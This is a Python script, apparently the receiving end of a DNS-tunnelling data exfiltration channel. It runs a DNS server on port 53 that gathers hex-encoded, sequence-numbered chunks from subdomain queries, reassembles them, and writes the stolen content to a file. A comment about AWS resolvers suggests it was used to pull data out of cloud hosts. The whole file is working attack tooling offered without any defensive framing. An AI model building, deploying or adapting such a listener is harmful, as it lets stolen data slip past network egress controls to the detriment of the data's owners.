#!/usr/bin/env python3
"""DNS receiver that collects sequenced hex-encoded chunks and writes to output file."""

from dnslib.server import DNSServer, BaseResolver
from dnslib import RR, QTYPE, A
import os
import threading
import sys

DOMAIN = os.environ.get("DOMAIN", "your-domain.example")
OUTPUT = "/tmp/exfil_output.txt"

chunks = {}  # seq -> hex data
seen = set()
lock = threading.Lock()
expected_total = None
started = False
finished = False


class ExfilReceiver(BaseResolver):
    def resolve(self, request, handler):
        global expected_total, started, finished

        qname = str(request.q.qname).rstrip(".")
        suffix = f".dns.{DOMAIN}"

        if qname.endswith(suffix):
            label = qname[: -len(suffix)]

            with lock:
                if label in seen:
                    pass  # duplicate from AWS resolvers
                else:
                    seen.add(label)

                    # Start marker: s.<total>
                    if label.startswith("s."):
                        expected_total = int(label[2:])
                        started = True
                        print(f"[START] Expecting {expected_total} chunks")

                    # End marker: e.<total>
                    elif label.startswith("e."):
                        finished = True
                        print(f"[END] Received {len(chunks)}/{expected_total} chunks")
                        self._write_output()

                    # Data chunk: <seq_hex>.<hex_data>
                    elif "." in label:
                        parts = label.split(".", 1)
                        try:
                            seq = int(parts[0], 16)
                            data = parts[1]
                            chunks[seq] = data
                            print(f"[CHUNK {seq:4d}] {data[:40]}...")
                        except (ValueError, IndexError):
                            print(f"[UNKNOWN] {label}")

                    # Check if we can assemble (in case end marker arrives before last data)
                    if finished and expected_total and len(chunks) >= expected_total:
                        self._write_output()

        reply = request.reply()
        reply.add_answer(RR(request.q.qname, QTYPE.A, rdata=A("1.2.3.4"), ttl=60))
        return reply

    def _write_output(self):
        # Sort by sequence number and concatenate hex data
        sorted_hex = "".join(chunks[k] for k in sorted(chunks.keys()))
        try:
            decoded = bytes.fromhex(sorted_hex).decode(errors="replace")
            with open(OUTPUT, "w") as f:
                f.write(decoded)
            print(f"\n[REASSEMBLED] Written to {OUTPUT}")
            print(f"{'=' * 50}")
            print(decoded)
            print(f"{'=' * 50}\n")
        except ValueError as e:
            print(f"[ERROR] Hex decode failed: {e}")


if __name__ == "__main__":
    out = sys.argv[1] if len(sys.argv) > 1 else OUTPUT
    OUTPUT = out
    server = DNSServer(ExfilReceiver(), port=53, address="0.0.0.0")
    print(f"DNS receiver listening on :53 for *.dns.{DOMAIN}")
    print(f"Output file: {OUTPUT}")
    server.start()
